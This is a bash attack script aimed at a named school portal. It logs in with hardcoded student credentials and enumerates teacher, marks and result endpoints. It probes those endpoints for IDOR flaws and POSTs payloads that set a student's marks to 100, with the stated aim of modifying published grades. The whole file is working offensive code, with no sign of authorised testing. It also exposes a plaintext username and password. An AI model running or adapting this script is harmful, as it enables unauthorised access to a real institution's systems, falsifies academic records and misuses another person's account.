#!/bin/bash
# Find and exploit teacher panel for result modification

BASE_URL="https://portal.cloudcampus24.com"
COOKIE_FILE="/tmp/teacher_hunt_cookies.txt"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
RED='\033[0;31m'
CYAN='\033[0;36m'
NC='\033[0m'

echo "================================================================================"
printf "${CYAN}Teacher Panel Discovery & Result Modification Attack${NC}\n"
echo "================================================================================"
echo ""
printf "${YELLOW}[*] Objective: Find teacher panel and modify published results${NC}\n"
echo ""

# Re-establish authenticated session
printf "${YELLOW}[*] Establishing authenticated session...${NC}\n"
csrf=$(curl -s -k --cookie-jar "$COOKIE_FILE" "${BASE_URL}/UserAuth/Login" | \
    grep -o '__RequestVerificationToken.*value="[^"]*"' | grep -o 'value="[^"]*"' | cut -d'"' -f2)

curl -s -k -L -X POST \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "UserName=DHA570292@dcc&Password=Byazid129&__RequestVerificationToken=${csrf}" \
    --cookie-jar "$COOKIE_FILE" --cookie "$COOKIE_FILE" \
    "${BASE_URL}/UserAuth/Login" > /dev/null

printf "${GREEN}[+] Session established${NC}\n\n"

# Step 1: Search for teacher/marks/results related endpoints
printf "${YELLOW}[STEP 1] Enumerating Teacher & Result Management Endpoints${NC}\n"
echo "================================================================================"
echo ""

teacher_endpoints=(
    # Teacher panels
    "/Teacher"
    "/Teacher/Dashboard"
    "/Teacher/Panel"
    "/Teacher/Index"
    "/Teacher/Home"
    "/TeacherPanel"
    "/Faculty"
    "/Faculty/Dashboard"
    "/Instructor"
    "/Instructor/Dashboard"
    
    # Result/Marks management
    "/Result"
    "/Result/Upload"
    "/Result/Entry"
    "/Result/Manage"
    "/Result/Edit"
    "/Result/Update"
    "/Result/Publish"
    "/Marks"
    "/Marks/Entry"
    "/Marks/Upload"
    "/Marks/Edit"
    "/Marks/Update"
    "/Grade"
    "/Grade/Entry"
    "/Grade/Upload"
    "/Exam"
    "/Exam/Results"
    "/Exam/Marks"
    "/Exam/Entry"
    
    # Result APIs
    "/api/result"
    "/api/results"
    "/api/marks"
    "/api/grade"
    "/api/exam"
    "/Api/Result"
    "/Api/Marks"
    
    # Management/Administration
    "/Management/Results"
    "/Administration/Results"
    "/Admin/Results"
    "/Admin/Marks"
    
    # Exam Management System
    "/EMS"
    "/EMS/Results"
    "/EMS/Marks"
    "/ExamManagement"
    "/ResultManagement"
    "/MarksManagement"
    
    # Report related
    "/Report"
    "/Report/Entry"
    "/Report/Upload"
    "/Report/Manage"
)

printf "${YELLOW}[*] Testing ${#teacher_endpoints[@]} potential endpoints...${NC}\n\n"

accessible_endpoints=()

for endpoint in "${teacher_endpoints[@]}"; do
    response=$(curl -s -k -w "\n%{http_code}" \
        --cookie "$COOKIE_FILE" \
        "${BASE_URL}${endpoint}")
    
    status=$(echo "$response" | tail -1)
    content=$(echo "$response" | head -n -1)
    
    if [ "$status" = "200" ]; then
        # Check if it's not just an error page
        if echo "$content" | grep -qi "teacher\|marks\|result\|grade\|exam\|score" && \
           ! echo "$content" | grep -qi "not found\|404\|error\|forbidden"; then
            printf "${GREEN}[+] FOUND: ${endpoint} (${status})${NC}\n"
            accessible_endpoints+=("$endpoint")
            echo "$content" > "/tmp/teacher_endpoint_${endpoint//\//_}.html"
            
            # Check for specific functionality
            if echo "$content" | grep -qi "upload\|entry\|edit\|modify\|update"; then
                printf "${CYAN}    [!] Contains modification functionality!${NC}\n"
            fi
        fi
    elif [ "$status" = "302" ] || [ "$status" = "301" ]; then
        location=$(echo "$response" | grep -i "^Location:" | cut -d' ' -f2 | tr -d '\r\n')
        if [[ "$location" != *"Login"* ]] && [[ "$location" != *"Error"* ]]; then
            printf "${YELLOW}[~] Redirect: ${endpoint} -> ${location}${NC}\n"
        fi
    fi
done

printf "\n${GREEN}[*] Found ${#accessible_endpoints[@]} accessible endpoints${NC}\n\n"

# Step 2: Check student's own results page for clues
printf "${YELLOW}[STEP 2] Analyzing Student Result Access${NC}\n"
echo "================================================================================"
echo ""

student_result_endpoints=(
    "/Student/Result"
    "/Student/Results"
    "/Student/Marks"
    "/Student/Grade"
    "/Student/Transcript"
    "/Report/AccademicTranscript/Index"
    "/Student/Evaluation/Index"
)

for endpoint in "${student_result_endpoints[@]}"; do
    printf "${YELLOW}[*] Checking: ${endpoint}${NC}\n"
    
    content=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    echo "$content" > "/tmp/student_result_${endpoint//\//_}.html"
    
    # Look for API endpoints or form actions in the result page
    api_refs=$(echo "$content" | grep -Eo '(href|action|src|data-url)="[^"]*"' | \
        grep -Ei "result|mark|grade|exam" | cut -d'"' -f2 | sort -u)
    
    if [ -n "$api_refs" ]; then
        printf "${GREEN}[+] Found result-related references:${NC}\n"
        echo "$api_refs" | head -10 | sed 's/^/    /'
        echo ""
    fi
    
    # Look for result IDs or edit buttons
    if echo "$content" | grep -Eqi "edit|modify|update|resultid|markid"; then
        printf "${CYAN}[!] Page contains edit/modify references!${NC}\n"
        echo "$content" | grep -Eio '(resultid|markid|examid)=[0-9]+' | head -5 | sed 's/^/    /'
        echo ""
    fi
done

# Step 3: Test for IDOR in result modification
printf "${YELLOW}[STEP 3] Testing IDOR in Result Modification${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Attempting to access/modify results via IDOR${NC}\n\n"

# Try to access result entry/edit with different IDs
result_manipulation_endpoints=(
    "/Result/Entry?id=1"
    "/Result/Edit?id=1"
    "/Result/Update?resultId=1"
    "/Marks/Entry?studentId=1"
    "/Marks/Edit?id=1"
    "/Marks/Update?id=1"
    "/Grade/Entry?studentId=1"
    "/api/result/1"
    "/api/marks/1"
)

for endpoint in "${result_manipulation_endpoints[@]}"; do
    response=$(curl -s -k -w "\n%{http_code}" \
        --cookie "$COOKIE_FILE" \
        "${BASE_URL}${endpoint}")
    
    status=$(echo "$response" | tail -1)
    content=$(echo "$response" | head -n -1)
    
    if [ "$status" = "200" ]; then
        if echo "$content" | grep -qi "marks\|grade\|score\|result" && \
           echo "$content" | grep -qvi "not found\|error"; then
            printf "${GREEN}[+] Accessible: ${endpoint}${NC}\n"
            echo "$content" > "/tmp/result_idor_${endpoint//\//_}.html"
            
            # Check if it's an edit form
            if echo "$content" | grep -qi "form\|input\|submit"; then
                printf "${CYAN}    [!] Contains editable form!${NC}\n"
                echo "$content" | grep -Eo 'name="[^"]+"' | cut -d'"' -f2 | sort -u | head -10 | sed 's/^/        /'
            fi
        fi
    fi
done

echo ""

# Step 4: Search for result upload/entry forms
printf "${YELLOW}[STEP 4] Searching for Result Upload Forms${NC}\n"
echo "================================================================================"
echo ""

# Search all downloaded HTML for forms with result-related fields
printf "${YELLOW}[*] Analyzing forms in accessible pages...${NC}\n\n"

for html_file in /tmp/teacher_endpoint_*.html /tmp/student_result_*.html; do
    if [ -f "$html_file" ]; then
        # Extract forms
        forms=$(grep -Eo '<form[^>]*action="[^"]*"' "$html_file" 2>/dev/null)
        
        if [ -n "$forms" ]; then
            form_action=$(echo "$forms" | grep -Eo 'action="[^"]*"' | cut -d'"' -f2)
            
            if echo "$form_action" | grep -Eqi "result|mark|grade|exam"; then
                printf "${GREEN}[+] Found result form in: $(basename $html_file)${NC}\n"
                printf "${CYAN}    Action: $form_action${NC}\n"
                
                # Get form fields
                grep -Eo 'name="[^"]+"' "$html_file" | cut -d'"' -f2 | \
                    grep -Ei "result|mark|grade|score|exam|student" | \
                    sort -u | sed 's/^/        Field: /'
                echo ""
            fi
        fi
    fi
done

# Step 5: Try to post result data directly
printf "${YELLOW}[STEP 5] Attempting Direct Result Modification${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Testing direct result submission endpoints${NC}\n\n"

# Try to submit modified results
result_submit_endpoints=(
    "/Result/Save"
    "/Result/Submit"
    "/Result/Update"
    "/Marks/Save"
    "/Marks/Submit"
    "/Marks/Update"
    "/api/result/update"
    "/api/marks/save"
)

# Sample result data
csrf_fresh=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}/" | \
    grep -o '__RequestVerificationToken.*value="[^"]*"' | \
    grep -o 'value="[^"]*"' | cut -d'"' -f2)

for endpoint in "${result_submit_endpoints[@]}"; do
    printf "${YELLOW}[*] Testing: ${endpoint}${NC}\n"
    
    # Try with different payload formats
    payloads=(
        "studentId=37703&marks=100&subject=Math&examId=1&__RequestVerificationToken=${csrf_fresh}"
        "StudentId=37703&Marks=100&SubjectId=1&ExamId=1"
        '{"studentId":"37703","marks":100,"subject":"Math"}'
    )
    
    for payload in "${payloads[@]}"; do
        if [[ "$payload" == "{"* ]]; then
            content_type="application/json"
        else
            content_type="application/x-www-form-urlencoded"
        fi
        
        response=$(curl -s -k -X POST \
            --cookie "$COOKIE_FILE" \
            -H "Content-Type: ${content_type}" \
            -d "$payload" \
            "${BASE_URL}${endpoint}")
        
        if echo "$response" | grep -qi "success\|saved\|updated"; then
            printf "${GREEN}[!!!] RESULT MODIFICATION SUCCESSFUL!${NC}\n"
            printf "${GREEN}    Endpoint: ${endpoint}${NC}\n"
            printf "${GREEN}    Payload: ${payload:0:50}...${NC}\n"
            echo "$response" | head -20
            echo ""
        fi
    done
done

echo ""

# Step 6: Check for bulk upload functionality
printf "${YELLOW}[STEP 6] Testing Bulk Result Upload${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Looking for CSV/Excel upload functionality${NC}\n\n"

upload_endpoints=(
    "/Result/Upload"
    "/Result/BulkUpload"
    "/Result/Import"
    "/Marks/Upload"
    "/Marks/BulkUpload"
    "/Marks/Import"
)

for endpoint in "${upload_endpoints[@]}"; do
    response=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    
    if echo "$response" | grep -qi "upload\|file\|csv\|excel\|import"; then
        printf "${GREEN}[+] Found upload page: ${endpoint}${NC}\n"
        echo "$response" > "/tmp/upload_${endpoint//\//_}.html"
        
        # Extract upload form details
        echo "$response" | grep -Eo 'type="file"[^>]*' | sed 's/^/    /'
        echo "$response" | grep -Eo 'accept="[^"]*"' | sed 's/^/    /'
    fi
done

echo ""
echo "================================================================================"
printf "${CYAN}Teacher Panel Discovery Complete${NC}\n"
echo "================================================================================"
printf "\n${YELLOW}[*] Summary of accessible endpoints: ${#accessible_endpoints[@]}${NC}\n"

if [ ${#accessible_endpoints[@]} -gt 0 ]; then
    for ep in "${accessible_endpoints[@]}"; do
        echo "    - $ep"
    done
fi

echo ""
printf "${YELLOW}[*] All captured pages saved to /tmp/teacher_endpoint_*.html${NC}\n"
printf "${YELLOW}[*] Review these files for result modification opportunities${NC}\n"
